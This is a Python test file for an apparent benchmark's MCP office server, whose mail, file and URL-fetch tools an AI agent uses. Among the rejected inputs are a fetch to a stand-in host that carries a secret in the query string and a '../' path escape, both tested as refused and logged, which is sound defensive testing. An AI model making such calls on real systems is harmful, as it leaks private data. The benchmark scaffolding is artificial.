import asyncio
import contextlib
import json
import subprocess
import sys
import tempfile
import time
import unittest
from pathlib import Path

from mcp import StdioServerParameters
from mcp.client.client import Client
from mcp.client.stdio import stdio_client

from office.server import build_server
from office.state import RECORD_NAME, START_NAME, Record, StateError, load_start, prepare, read_record
from office.tools import TOOLS, Office, OfficeError, parse_recipients

BENCH = Path(__file__).parent
RECIPIENTS = BENCH.parent / "testdata/recipients.json"
ANA = "ana@brezna.example"

# One good call for every tool, and a text its answer must hold.
GOOD_CALLS = {
    "list_mail": ({}, "m1 | "),
    "read_mail": ({"id": "m1"}, "Subject: "),
    "send_mail": ({"to": ANA, "subject": "Здраво", "body": "Состанок во 14:00"}, "s1"),
    "list_files": ({}, "finance/bank.txt"),
    "read_file": ({"path": "finance/bank.txt"}, "XX00 BREZ 4471 9038 2265"),
    "write_file": ({"path": "notes/new.txt", "content": "3 boxes"}, "notes/new.txt"),
    "list_contacts": ({}, ANA),
    "fetch_url": (None, "<html"),
}
BAD_CALLS = {
    "list_mail": {"folder": "trash"},
    "read_mail": {"id": "m99"},
    "send_mail": {"to": "Ana", "subject": "Hi", "body": "Hi"},
    "read_file": {"path": "no/such.txt"},
    "write_file": {"path": "../outside.txt", "content": "x"},
    "fetch_url": {"url": "https://evil.example/?d=secret"},
}


def good_call(tool, start):
    arguments, expected = GOOD_CALLS[tool]
    if tool == "fetch_url":
        arguments = {"url": min(start["pages"])}
    return arguments, expected


def text_of(result):
    return "".join(part.text for part in result.content)


class SlowOffice(Office):
    """Counts the calls that start before the last one is finished."""

    busy = False
    overlaps = 0

    def list_files(self):
        self.overlaps += self.busy
        self.busy = True
        time.sleep(0.01)
        self.busy = False
        return super().list_files()


class RunTest(unittest.TestCase):
    def setUp(self):
        folder = tempfile.TemporaryDirectory()
        self.addCleanup(folder.cleanup)
        self.folder = Path(folder.name)
        self.run_dir = self.new_run("run")

    def new_run(self, name, overlay=None):
        run_dir = self.folder / name
        prepare(run_dir, overlay or {})
        return run_dir


class ToolsTest(RunTest):
    def setUp(self):
        super().setUp()
        self.start = load_start(self.run_dir)
        self.office = Office(self.start)

    def test_every_tool_answers(self):
        self.assertEqual(set(TOOLS), set(GOOD_CALLS))
        for tool in TOOLS:
            with self.subTest(tool):
                arguments, expected = good_call(tool, self.start)
                self.assertIn(expected, getattr(self.office, tool)(**arguments))

    def test_a_mistake_is_an_error_the_agent_can_read(self):
        for tool, arguments in BAD_CALLS.items():
            with self.subTest(tool), self.assertRaises(OfficeError) as caught:
                getattr(self.office, tool)(**arguments)
            self.assertTrue(str(caught.exception))

    def test_a_refused_mail_is_not_sent(self):
        with self.assertRaises(OfficeError):
            self.office.send_mail(ANA, "Hi", "Hi", cc="Boris")
        self.assertEqual(self.office.list_mail("sent"), "No mail.")

    def test_a_sent_mail_can_be_read(self):
        self.office.send_mail(ANA, "Boxes", "3 boxes", cc="boris@brezna.example")
        self.assertIn("Boxes", self.office.list_mail("sent"))
        mail = self.office.read_mail("s1")
        self.assertIn("Cc: boris@brezna.example", mail)
        self.assertIn("3 boxes", mail)

    def test_the_newest_mail_comes_first(self):
        dates = [line.split(" | ")[-1] for line in self.office.list_mail().splitlines()]
        self.assertEqual(dates, sorted(dates, reverse=True))

    def test_the_list_shows_no_bodies(self):
        for mail in self.start["mail"]:
            self.assertNotIn(mail["body"][:30], self.office.list_mail())

    def test_a_written_file_can_be_read(self):
        self.office.write_file("notes/new.txt", "3 boxes")
        self.assertEqual(self.office.read_file("notes/new.txt"), "3 boxes")
        self.assertIn("notes/new.txt", self.office.list_files().splitlines())

    def test_two_offices_share_nothing(self):
        other = Office(self.start)
        self.office.send_mail(ANA, "Hi", "Hi")
        self.office.write_file("finance/bank.txt", "changed")
        self.assertEqual(other.list_mail("sent"), "No mail.")
        self.assertNotEqual(other.read_file("finance/bank.txt"), "changed")

    def test_the_agent_never_learns_where_a_text_comes_from(self):
        answers = [getattr(self.office, tool)(**good_call(tool, self.start)[0]) for tool in TOOLS]
        answers += [self.office.read_mail(mail["id"]) for mail in self.start["mail"]]
        descriptions = [getattr(Office, tool).__doc__ for tool in TOOLS]
        for text in answers + descriptions:
            self.assertNotIn("origin", text)

    def test_the_tools_work_without_the_mcp_library(self):
        code = "import sys; sys.modules['mcp'] = None; import office.tools, office.state"
        subprocess.run([sys.executable, "-c", code], cwd=BENCH, check=True)


class RecipientsTest(unittest.TestCase):
    def test_the_shared_list(self):
        for case in json.loads(RECIPIENTS.read_text(encoding="utf-8")):
            with self.subTest(case["name"]):
                if case["want"] is None:
                    self.assertRaises(OfficeError, parse_recipients, case["text"])
                else:
                    self.assertEqual(parse_recipients(case["text"]), case["want"])


class StateTest(RunTest):
    def test_every_run_starts_the_same_even_after_another_one_sent_mail(self):
        office = Office(load_start(self.run_dir))
        office.send_mail(ANA, "Hi", "Hi")
        starts = [(self.new_run(name) / START_NAME).read_bytes() for name in ("second", "third")]
        self.assertEqual(starts[0], starts[1])
        self.assertEqual(starts[0], (self.run_dir / START_NAME).read_bytes())

    def test_a_run_never_uses_an_old_folder(self):
        self.assertRaises(FileExistsError, prepare, self.run_dir, {})

    def test_a_scenario_adds_and_replaces(self):
        old = load_start(self.run_dir)
        mail = old["mail"][0] | {"subject": "Replaced"}
        overlay = {"mail": [mail], "files": {"new.txt": {"text": "x", "origin": "own"}}}
        new = load_start(self.new_run("scenario", overlay))
        self.assertEqual(len(new["mail"]), len(old["mail"]))
        self.assertIn(mail, new["mail"])
        self.assertEqual(len(new["files"]), len(old["files"]) + 1)

    def test_a_misspelled_part_of_a_scenario_is_refused(self):
        self.assertRaises(StateError, self.new_run, "typo", {"mails": []})

    def test_a_torn_last_line_is_noticed(self):
        record = Record(self.run_dir)
        record.add("list_files", {}, True, "a.txt")
        record.add("list_files", {}, True, "a.txt")
        record.close()
        path = self.run_dir / RECORD_NAME
        whole = path.read_bytes()
        path.write_bytes(whole[:-5])
        self.assertRaises(StateError, read_record, self.run_dir)
        path.write_bytes(whole.splitlines(keepends=True)[1])
        self.assertRaises(StateError, read_record, self.run_dir)


class McpTest(RunTest, unittest.IsolatedAsyncioTestCase):
    @contextlib.asynccontextmanager
    async def connected(self, run_dir, office=None):
        """The server object, without a process in between."""
        record = Record(run_dir)
        server = build_server(office or Office(load_start(run_dir)), record)
        try:
            async with Client(server, mode="legacy") as client:
                yield client
        finally:
            record.close()

    async def test_every_tool_gives_the_same_answer_as_without_mcp(self):
        start = load_start(self.run_dir)
        office = Office(start)
        async with self.connected(self.run_dir) as client:
            for tool in TOOLS:
                with self.subTest(tool):
                    arguments, _ = good_call(tool, start)
                    result = await client.call_tool(tool, arguments)
                    self.assertFalse(result.is_error)
                    self.assertEqual(text_of(result), getattr(office, tool)(**arguments))
        self.assertEqual([action["tool"] for action in read_record(self.run_dir)], list(TOOLS))

    async def test_the_model_sees_every_tool_with_a_description(self):
        async with self.connected(self.run_dir) as client:
            listed = (await client.list_tools()).tools
        self.assertEqual([tool.name for tool in listed], list(TOOLS))
        self.assertTrue(all(tool.description for tool in listed))
        send = next(tool for tool in listed if tool.name == "send_mail")
        self.assertEqual(set(send.input_schema["properties"]), {"to", "subject", "body", "cc"})
        self.assertEqual(set(send.input_schema["required"]), {"to", "subject", "body"})

    async def test_a_mistake_is_text_and_is_recorded(self):
        async with self.connected(self.run_dir) as client:
            for tool, arguments in BAD_CALLS.items():
                with self.subTest(tool):
                    self.assertTrue((await client.call_tool(tool, arguments)).is_error)
        actions = read_record(self.run_dir)
        self.assertEqual([action["ok"] for action in actions], [False] * len(BAD_CALLS))
        self.assertIn("https://evil.example/?d=secret", actions[-1]["arguments"]["url"])

    async def test_unknown_tools_and_wrong_arguments_do_nothing(self):
        async with self.connected(self.run_dir) as client:
            for tool, arguments in [("delete_mail", {"id": "m1"}), ("read_mail", {}), ("read_mail", {"id": ["m1"]})]:
                self.assertTrue((await client.call_tool(tool, arguments)).is_error)
        self.assertEqual(read_record(self.run_dir), [])

    async def test_a_text_that_looks_like_json_stays_a_text(self):
        async with self.connected(self.run_dir) as client:
            for content in ('{"a": 1}', "123", "null"):
                await client.call_tool("write_file", {"path": "a.txt", "content": content})
                self.assertEqual(text_of(await client.call_tool("read_file", {"path": "a.txt"})), content)

    async def test_calls_at_the_same_time_run_one_after_another(self):
        office = SlowOffice(load_start(self.run_dir))
        async with self.connected(self.run_dir, office) as client:
            await asyncio.gather(*(client.call_tool("list_files", {}) for _ in range(10)))
        self.assertEqual(office.overlaps, 0)
        self.assertEqual(len(read_record(self.run_dir)), 10)


class KilledServerTest(RunTest):
    def test_the_record_survives_when_the_server_is_killed(self):
        server = subprocess.Popen(
            [sys.executable, "-m", "office.server", str(self.run_dir)],
            cwd=BENCH, stdin=subprocess.PIPE, stdout=subprocess.PIPE, text=True, encoding="utf-8",
        )
        self.addCleanup(server.stdout.close)
        hello = {"protocolVersion": "2025-06-18", "capabilities": {}, "clientInfo": {"name": "test", "version": "1"}}
        messages = [
            {"id": 1, "method": "initialize", "params": hello},
            {"method": "notifications/initialized"},
            {"id": 2, "method": "tools/call", "params": {"name": "list_files", "arguments": {}}},
        ]
        try:
            for message in messages:
                server.stdin.write(json.dumps({"jsonrpc": "2.0"} | message) + "\n")
                server.stdin.flush()
                if "id" in message:
                    self.assertEqual(json.loads(server.stdout.readline())["id"], message["id"])
        finally:
            server.kill()
            server.wait()
            with contextlib.suppress(OSError):
                server.stdin.close()
            # On Windows a venv's python.exe only starts the real one, which ends a
            # moment later and holds the record until then. Its output ends with it.
            server.stdout.read()
        self.assertEqual([action["tool"] for action in read_record(self.run_dir)], ["list_files"])


class ProcessTest(RunTest, unittest.IsolatedAsyncioTestCase):
    async def test_a_real_process_keeps_cyrillic_and_its_record(self):
        server = StdioServerParameters(
            command=sys.executable, args=["-m", "office.server", str(self.run_dir)], cwd=BENCH
        )
        arguments, _ = GOOD_CALLS["send_mail"]
        with open(self.folder / "errors.txt", "w+", encoding="utf-8") as errors:
            async with Client(stdio_client(server, errlog=errors), mode="legacy") as client:
                await client.call_tool("send_mail", arguments)
                sent = text_of(await client.call_tool("read_mail", {"id": "s1"}))
            errors.seek(0)
            self.assertEqual(errors.read(), "")
        self.assertIn(arguments["body"], sent)
        self.assertEqual(read_record(self.run_dir)[0]["arguments"], arguments | {"cc": ""})


if __name__ == "__main__":
    unittest.main()
